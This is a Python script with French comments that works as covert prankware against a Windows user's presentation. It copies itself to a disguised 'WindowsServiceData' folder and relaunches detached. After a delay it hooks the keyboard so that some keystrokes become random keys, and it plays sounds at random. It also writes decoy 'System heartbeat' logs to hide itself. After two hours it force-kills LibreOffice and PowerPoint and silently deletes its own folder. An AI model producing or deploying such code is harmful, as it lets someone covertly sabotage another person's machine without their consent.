import atexit
import ctypes
import datetime
import os
import random
import shutil
import string
import subprocess
import sys
import threading
import time
from pathlib import Path

# --- AJOUT CLAVIER ---
try:
    import keyboard
except ImportError:
    keyboard = None

try:
    import pygame
except ImportError:
    pygame = None
try:
    import winsound
except Exception:
    winsound = None

# --- CONFIGURATION DES CHEMINS ---
TEMP_DIR = Path(os.environ.get("LOCALAPPDATA", r"C:\Temp")) / "WindowsServiceData"
NOM_SCRIPT = "service_task.py"
NOM_DIAPO = "tx.odp"
NOM_DOSSIER_SONS = "sons_data"

DIAPO_DEST = TEMP_DIR / NOM_DIAPO
SONS_DEST = TEMP_DIR / NOM_DOSSIER_SONS
SCRIPT_DEST = TEMP_DIR / NOM_SCRIPT
PID_FILE = TEMP_DIR / ".service_task.pid"
STOP_EVENT = threading.Event()

# Timing
SOUND_DELAY = 0.5 * 60  # Les touches commenceront aussi après ce délai
SOUND_INTERVAL_MIN = 15.0
SOUND_INTERVAL_MAX = 20.0

# --- CONFIGURATION DU REMAPPAGE CLAVIER ---
RANDOM_KEYS = [
    *list("abcdefghijklmnopqrstuvwxyz"),
    *list("0123456789"),
    "space", "enter", "tab", "backspace", "comma", "dot",
    "slash", "semicolon", "'", "[", "]", "-", "=", "\\", "`"
]
ignore_next = False

# --- FONCTIONS DU CLAVIER ---
def choose_random_key(current):
    dst = random.choice(RANDOM_KEYS)
    while dst == current:
        dst = random.choice(RANDOM_KEYS)
    return dst

def on_key(event):
    global ignore_next
    if event.event_type != "down":
        return
    if event.name == "esc":
        keyboard.unhook_all()
        return
    if ignore_next:
        ignore_next = False
        return
    if random.random() < 0.15:
        dst = choose_random_key(event.name)
        event.suppress = True
        ignore_next = True
        keyboard.send(dst)

def gerer_clavier_differe(stop_event: threading.Event, start_at: float):
    """Attend la fin du délai initial avant d'activer le crochet (hook) du clavier."""
    if keyboard is None:
        print("keyboard: bibliothèque non installée, remappage désactivé.")
        return

    # Attente synchronisée avec le SOUND_DELAY
    while not stop_event.is_set():
        remaining = start_at - time.monotonic()
        if remaining <= 0:
            break
        stop_event.wait(min(remaining, 0.5))

    if stop_event.is_set():
        return

    print("keyboard: activation du remappage de touches.")
    keyboard.hook(on_key)

    # Reste actif tant que l'événement d'arrêt n'est pas déclenché
    while not stop_event.is_set():
        stop_event.wait(1.0)
    
    keyboard.unhook_all()


# --- COPIE / VÉRIFICATION PROCESSUS (Inchangé) ---
def _copy_file_with_retry(src: Path | str, dst: Path | str, attempts: int = 3, wait_seconds: float = 0.5) -> bool:
    src_path = Path(src)
    dst_path = Path(dst)
    for attempt in range(1, attempts + 1):
        try:
            if dst_path.exists():
                try: dst_path.unlink()
                except OSError: pass
            shutil.copy2(str(src_path), str(dst_path))
            return True
        except PermissionError:
            if attempt == attempts: raise
            time.sleep(wait_seconds)
        except OSError as exc:
            if attempt == attempts or getattr(exc, "winerror", None) != 32: raise
            time.sleep(wait_seconds)
    return False

def _read_pid_file() -> int | None:
    try: return int(PID_FILE.read_text(encoding="utf-8").strip())
    except Exception: return None

def _is_process_running(pid: int) -> bool:
    try: os.kill(pid, 0)
    except OSError: return False
    return True

def _temp_instance_is_running() -> bool:
    pid = _read_pid_file()
    if pid is None: return False
    if not _is_process_running(pid):
        try: PID_FILE.unlink()
        except OSError: pass
        return False
    return True

def _cleanup_pid_file() -> None:
    try: PID_FILE.unlink()
    except OSError: pass

def _register_pid_file() -> None:
    TEMP_DIR.mkdir(parents=True, exist_ok=True)
    PID_FILE.write_text(str(os.getpid()), encoding="utf-8")
    atexit.register(_cleanup_pid_file)

def _mci_send_command(command: str) -> int:
    return ctypes.windll.winmm.mciSendStringW(command, None, 0, None)

def _play_sound_invisible(file_path: str) -> str | None:
    if winsound is not None and file_path.lower().endswith(".wav"):
        try:
            winsound.PlaySound(file_path, winsound.SND_FILENAME | winsound.SND_ASYNC)
            return None
        except Exception: pass
    alias = f"sound_{int(time.time() * 1000)}"
    try:
        if _mci_send_command(f'open "{file_path}" alias {alias}') != 0: return None
        if _mci_send_command(f'play {alias}') != 0:
            _mci_send_command(f'close {alias}')
            return None
        return alias
    except Exception: return None

def _close_sound_alias(alias: str) -> None:
    try: _mci_send_command(f'close {alias}')
    except Exception: pass

def generer_bruit_logs() -> None:
    prefixes = ["sys_check", "win_update", "kern_log"]
    TEMP_DIR.mkdir(parents=True, exist_ok=True)
    for _ in range(20):
        name = f"{random.choice(prefixes)}_{''.join(random.choices(string.digits, k=4))}.log"
        path = TEMP_DIR / name
        try: path.write_text(f"{datetime.datetime.now()} [INFO] System heartbeat OK\n", encoding="utf-8")
        except OSError: continue

# --- FONCTION AUDIO (Inchangée) ---
def jouer_sons_aleatoires(stop_event: threading.Event, first_play_at: float, min_interval: float, max_interval: float) -> None:
    if pygame is None:
        if not SONS_DEST.exists(): return
        extensions = (".mp3", ".wav", ".ogg", ".m4a")
        liste_sons = [p for p in SONS_DEST.iterdir() if p.suffix.lower() in extensions and p.is_file()]
        if not liste_sons: return

        while first_play_at is not None and not stop_event.is_set():
            remaining = first_play_at - time.monotonic()
            if remaining <= 0: break
            stop_event.wait(min(remaining, 0.5))

        while not stop_event.is_set():
            alias = None
            try:
                son = random.choice(liste_sons)
                file_path = str(son)
                alias = _play_sound_invisible(file_path)
            except Exception: pass
            if stop_event.is_set():
                if alias: _close_sound_alias(alias)
                break
            interval = random.uniform(min_interval, max_interval)
            stop_event.wait(interval)
            if alias: _close_sound_alias(alias)
        return

    if not SONS_DEST.exists(): return
    try:
        pygame.mixer.pre_init(44100, -16, 2, 2048)
        pygame.mixer.init()
    except Exception:
        try: pygame.mixer.quit()
        except Exception: pass
        return

    extensions = (".mp3", ".wav", ".ogg", ".m4a")
    liste_sons = [p for p in SONS_DEST.iterdir() if p.suffix.lower() in extensions and p.is_file()]
    if not liste_sons:
        try: pygame.mixer.quit()
        except Exception: pass
        return

    while first_play_at is not None and not stop_event.is_set():
        remaining = first_play_at - time.monotonic()
        if remaining <= 0: break
        stop_event.wait(min(remaining, 0.5))

    if stop_event.is_set():
        try: pygame.mixer.quit()
        except Exception: pass
        return

    while not stop_event.is_set():
        try:
            son_choisi = random.choice(liste_sons)
            pygame.mixer.music.load(str(son_choisi))
            pygame.mixer.music.play()
            while pygame.mixer.music.get_busy() and not stop_event.is_set():
                stop_event.wait(0.5)
        except Exception: pass
        if stop_event.is_set(): break
        interval = random.uniform(min_interval, max_interval)
        stop_event.wait(interval)
    try: pygame.mixer.music.stop()
    except Exception: pass
    try: pygame.mixer.quit()
    except Exception: pass

def stop_presentation() -> None:
    targets = ["soffice.bin", "soffice.exe", "simpress.exe", "powerpnt.exe"]
    for process_name in targets:
        subprocess.run(["taskkill", "/f", "/im", process_name, "/t"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, shell=False)


# --- MODIFICATION DE LA MISSION PRINCIPALE ---
def mission() -> None:
    _register_pid_file()

    total_seconds = 2 * 60 * 60
    play_at = time.monotonic() + SOUND_DELAY  # Heure exacte du déclenchement commun
    
    print(f"mission: Début. Attente de {SOUND_DELAY} secondes avant l'activation de l'audio et du clavier.")

    # 1. Thread pour l'audio
    audio_thread = threading.Thread(
        target=jouer_sons_aleatoires,
        args=(STOP_EVENT, play_at, SOUND_INTERVAL_MIN, SOUND_INTERVAL_MAX),
        daemon=True,
    )
    audio_thread.start()

    # 2. Thread pour le clavier (Utilise le même 'play_at' pour se synchroniser)
    clavier_thread = threading.Thread(
        target=gerer_clavier_differe,
        args=(STOP_EVENT, play_at),
        daemon=True
    )
    clavier_thread.start()

    generer_bruit_logs()

    if DIAPO_DEST.exists():
        try: os.startfile(str(DIAPO_DEST))
        except OSError: pass

    # Attente de la fin de la mission
    time.sleep(total_seconds)
    stop_presentation()

    # Nettoyage des threads
    STOP_EVENT.set()
    audio_thread.join(timeout=5)
    clavier_thread.join(timeout=5)

    # Auto-suppression finale
    cmd_del = f'timeout /t 5 & rd /s /q "{TEMP_DIR}"'
    subprocess.Popen(cmd_del, shell=True, creationflags=0x08000000, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    sys.exit(0)


def installer_et_lancer() -> bool:
    current_script = Path(__file__).resolve()
    if current_script.parent.resolve() == TEMP_DIR.resolve():
        return False

    if _temp_instance_is_running():
        print("Une instance est déjà en cours. Sortie.")
        return True

    TEMP_DIR.mkdir(parents=True, exist_ok=True)
    _copy_file_with_retry(current_script, SCRIPT_DEST)

    source_diapo = current_script.parent / NOM_DIAPO
    if source_diapo.exists():
        try: _copy_file_with_retry(source_diapo, DIAPO_DEST)
        except OSError: pass

    source_sons = current_script.parent / NOM_DOSSIER_SONS
    if source_sons.exists():
        if SONS_DEST.exists(): shutil.rmtree(str(SONS_DEST))
        shutil.copytree(str(source_sons), str(SONS_DEST))

    subprocess.Popen(
        [sys.executable, str(SCRIPT_DEST)],
        creationflags=0x00000008,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        shell=False,
    )
    print("Installation terminée.")
    return True


if __name__ == "__main__":
    if not installer_et_lancer():
        mission()